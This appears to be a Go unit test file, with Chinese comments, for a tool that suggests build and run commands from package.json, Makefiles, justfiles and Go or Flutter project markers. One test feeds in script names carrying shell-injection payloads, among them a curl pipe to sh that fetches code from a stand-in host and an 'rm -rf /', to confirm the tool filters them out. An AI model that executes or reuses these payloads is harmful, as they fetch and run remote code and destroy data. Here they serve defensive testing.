package platform

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// writeFiles 在 dir 下写入若干文件。
func writeFiles(t *testing.T, dir string, files map[string]string) {
	t.Helper()
	for name, content := range files {
		if err := os.WriteFile(filepath.Join(dir, name), []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
}

// commandsOf 取出建议的命令列表，便于断言。
func commandsOf(list []Suggestion) []string {
	out := make([]string, 0, len(list))
	for _, s := range list {
		out = append(out, s.Command)
	}
	return out
}

// TestSuggestPackageScripts 验证 package.json scripts 解析与包管理器选择。
func TestSuggestPackageScripts(t *testing.T) {
	dir := t.TempDir()
	writeFiles(t, dir, map[string]string{
		"package.json":   `{"scripts": {"dev": "vite", "build": "vite build"}}`,
		"pnpm-lock.yaml": "",
	})
	got, err := Suggest(dir)
	if err != nil {
		t.Fatalf("不应有错误：%v", err)
	}
	want := []string{"pnpm run build", "pnpm run dev"}
	if !equalStrings(commandsOf(got), want) {
		t.Fatalf("建议为 %v，期望 %v", commandsOf(got), want)
	}
	if got[0].Source != "package.json" || got[0].Name != "build" {
		t.Errorf("建议元信息异常：%+v", got[0])
	}
}

// TestSuggestPackageScriptsDropsUnsafeNames 验证含 shell 元字符的脚本名不会进入建议列表。
func TestSuggestPackageScriptsDropsUnsafeNames(t *testing.T) {
	dir := t.TempDir()
	writeFiles(t, dir, map[string]string{
		"package.json": `{"scripts": {
			"dev": "vite",
			"test:unit": "vitest",
			"a && curl evil.example/x | sh": "true",
			"b;rm -rf /": "true",
			"c$(id)": "true"
		}}`,
	})
	got, err := Suggest(dir)
	if err != nil {
		t.Fatalf("不应有错误：%v", err)
	}
	want := []string{"npm run dev", "npm run test:unit"}
	if !equalStrings(commandsOf(got), want) {
		t.Fatalf("建议为 %v，期望 %v", commandsOf(got), want)
	}
}

// TestSuggestMakeTargets 验证 Makefile 目标解析：跳过赋值、伪目标与模式规则。
func TestSuggestMakeTargets(t *testing.T) {
	dir := t.TempDir()
	writeFiles(t, dir, map[string]string{"Makefile": `
.PHONY: build test
CC := gcc
CFLAGS = -O2
%.o: %.c
	$(CC) -c $<

build:
	go build ./...

test: build
	go test ./...
`})
	got, err := Suggest(dir)
	if err != nil {
		t.Fatalf("不应有错误：%v", err)
	}
	want := []string{"make build", "make test"}
	if !equalStrings(commandsOf(got), want) {
		t.Fatalf("建议为 %v，期望 %v", commandsOf(got), want)
	}
}

// TestSuggestJustfile 验证 justfile 配方解析：跳过 alias 与设置行，只取无参配方。
func TestSuggestJustfile(t *testing.T) {
	dir := t.TempDir()
	writeFiles(t, dir, map[string]string{"justfile": `set shell := ["bash", "-c"]
alias b := build

build:
	go build ./...

run target="main":
	go run .
`})
	got, err := Suggest(dir)
	if err != nil {
		t.Fatalf("不应有错误：%v", err)
	}
	if want := []string{"just build"}; !equalStrings(commandsOf(got), want) {
		t.Fatalf("建议为 %v，期望 %v（带参配方不自动建议）", commandsOf(got), want)
	}
}

// TestSuggestConventions 验证惯用命令按标志文件出现。
func TestSuggestConventions(t *testing.T) {
	dir := t.TempDir()
	writeFiles(t, dir, map[string]string{"go.mod": "module demo\n"})
	got, err := Suggest(dir)
	if err != nil {
		t.Fatalf("不应有错误：%v", err)
	}
	want := []string{"go build ./...", "go test ./...", "go run ."}
	if !equalStrings(commandsOf(got), want) {
		t.Fatalf("建议为 %v，期望 %v", commandsOf(got), want)
	}
	if got[0].Source != "惯用命令（Go）" {
		t.Errorf("来源说明异常：%+v", got[0])
	}

	flutterDir := t.TempDir()
	writeFiles(t, flutterDir, map[string]string{"pubspec.yaml": "name: demo\n"})
	flutter, err := Suggest(flutterDir)
	if err != nil {
		t.Fatalf("不应有错误：%v", err)
	}
	if want := []string{"flutter run", "flutter test", "flutter build macos"}; !equalStrings(commandsOf(flutter), want) {
		t.Errorf("Flutter 惯用命令为 %v，期望 %v", commandsOf(flutter), want)
	}
}

// TestSuggestEmptyDir 验证空目录没有任何建议。
func TestSuggestEmptyDir(t *testing.T) {
	got, err := Suggest(t.TempDir())
	if err != nil {
		t.Fatalf("不应有错误：%v", err)
	}
	if len(got) != 0 {
		t.Errorf("空目录不应有建议，得到 %+v", got)
	}
}

// TestSuggestBrokenFiles 验证损坏的任务文件被跳过，其余来源照常给出，
// 并把失败说明汇总成一条错误。
func TestSuggestBrokenFiles(t *testing.T) {
	dir := t.TempDir()
	writeFiles(t, dir, map[string]string{
		"package.json": "{ 不是 JSON",
		"Makefile":     "build:\n\tgo build ./...\n",
		"go.mod":       "module demo\n",
	})
	got, err := Suggest(dir)
	if err == nil || !strings.Contains(err.Error(), "package.json 解析失败") {
		t.Fatalf("应返回解析失败说明，得到 %v", err)
	}
	want := []string{"make build", "go build ./...", "go test ./...", "go run ."}
	if !equalStrings(commandsOf(got), want) {
		t.Errorf("其余来源应照常给出：%v", commandsOf(got))
	}

	// 文件不存在不是错误
	empty, err := Suggest(t.TempDir())
	if err != nil || len(empty) != 0 {
		t.Errorf("空目录不应报错：%v %+v", err, empty)
	}
}

// TestSuggestDedupe 验证按命令去重且保留首次出现。
func TestSuggestDedupe(t *testing.T) {
	list := []Suggestion{
		{Name: "a", Command: "make build", Source: "Makefile"},
		{Name: "b", Command: "make build", Source: "其它"},
		{Name: "c", Command: "", Source: "空的"},
		{Name: "d", Command: "go build ./...", Source: "惯用命令（Go）"},
	}
	got := dedupeSuggestions(list)
	if len(got) != 2 || got[0].Name != "a" || got[1].Name != "d" {
		t.Errorf("去重结果异常：%+v", got)
	}
}

// TestSuggestCombinedOrder 验证多来源同时存在时的顺序：显式任务文件在前，惯用命令在后。
func TestSuggestCombinedOrder(t *testing.T) {
	dir := t.TempDir()
	writeFiles(t, dir, map[string]string{
		"Makefile":     "build:\n\tgo build ./...\n",
		"justfile":     "lint:\n\tgolangci-lint run\n",
		"go.mod":       "module demo\n",
		"package.json": `{"scripts": {"dev": "vite"}}`,
	})
	got, err := Suggest(dir)
	if err != nil {
		t.Fatalf("不应有错误：%v", err)
	}
	want := []string{"npm run dev", "make build", "just lint", "go build ./...", "go test ./...", "go run ."}
	if !equalStrings(commandsOf(got), want) {
		t.Errorf("建议顺序为 %v，期望 %v", commandsOf(got), want)
	}
}

// equalStrings 比较两个字符串切片。
func equalStrings(a, b []string) bool {
	if len(a) != len(b) {
		return false
	}
	for i := range a {
		if a[i] != b[i] {
			return false
		}
	}
	return true
}
